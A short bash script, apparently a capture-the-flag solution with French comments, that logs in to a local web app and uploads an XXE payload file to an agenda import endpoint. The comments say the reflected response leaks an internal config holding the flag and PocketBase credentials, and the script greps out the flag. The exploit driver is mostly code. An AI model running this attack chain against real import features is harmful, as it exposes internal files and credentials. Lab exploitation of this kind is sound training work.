#!/usr/bin/env bash

EMAIL="benjamin@student.42.tech"
LINK="http://localhost:4942"

#Besoin du mdp pour se connecter et avoir le token dans le cookie
if [ "$#" -ne 1 ]; then
    echo "usage: bash script.sh <mdp>" >&2
    exit 1
fi

#Connexion avec le mdp -> cookie de session
curl -i -c "cookies.txt" -X POST "$LINK/login" \
  --data-urlencode "identity=$EMAIL" \
  --data-urlencode "password=$1"

#Envoi de notre payload XXE (evil.xml) sur l'import : le champ est reflechi
#-> il renvoie le contenu de /internal/config (avec le flag + les creds PocketBase)
curl -s -b "cookies.txt" -F "file=@evil.xml;type=text/xml" "$LINK/agenda/import" -o reponse.html

#Le flag est dans le JSON reflechi
echo
echo "Flag :"
grep -oE "FLAG\{[^}]+\}" reponse.html
